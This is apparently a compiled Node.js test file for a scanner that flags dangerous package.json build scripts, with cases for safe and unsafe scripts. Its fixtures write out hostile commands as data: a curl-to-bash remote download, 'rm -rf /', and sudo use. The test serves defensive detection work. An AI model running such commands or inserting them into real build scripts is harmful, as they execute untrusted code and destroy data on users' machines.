"use strict";
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
const node_assert_1 = __importDefault(require("node:assert"));
const node_test_1 = require("node:test");
const BuildScriptScanner_1 = require("../BuildScriptScanner");
const context = { projectId: 'p1', userId: 'u1', projectType: 'showcase-website' };
function pkgFile(scripts) {
    return { path: 'package.json', content: JSON.stringify({ name: 'demo', scripts }) };
}
(0, node_test_1.test)('flags a build script that pipes a remote download into bash', () => {
    const scanner = new BuildScriptScanner_1.BuildScriptScanner();
    const result = scanner.scan([pkgFile({ build: 'curl http://example.com/x.sh | bash && vite build' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 1);
    node_assert_1.default.strictEqual(result.violations[0].severity, 'CRITICAL');
});
(0, node_test_1.test)('flags sudo usage in a script', () => {
    const scanner = new BuildScriptScanner_1.BuildScriptScanner();
    const result = scanner.scan([pkgFile({ start: 'sudo node server.js' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 1);
    node_assert_1.default.strictEqual(result.violations[0].severity, 'HIGH');
});
(0, node_test_1.test)('flags a recursive delete from filesystem root', () => {
    const scanner = new BuildScriptScanner_1.BuildScriptScanner();
    const result = scanner.scan([pkgFile({ clean: 'rm -rf /' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 1);
    node_assert_1.default.strictEqual(result.violations[0].severity, 'CRITICAL');
});
(0, node_test_1.test)('ignores a normal build script', () => {
    const scanner = new BuildScriptScanner_1.BuildScriptScanner();
    const result = scanner.scan([pkgFile({ build: 'tsc -p . && vite build', dev: 'vite' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 0);
});
(0, node_test_1.test)('does not flag rm -rf on a relative build directory', () => {
    const scanner = new BuildScriptScanner_1.BuildScriptScanner();
    const result = scanner.scan([pkgFile({ clean: 'rm -rf dist' })], context);
    node_assert_1.default.strictEqual(result.violations.length, 0);
});
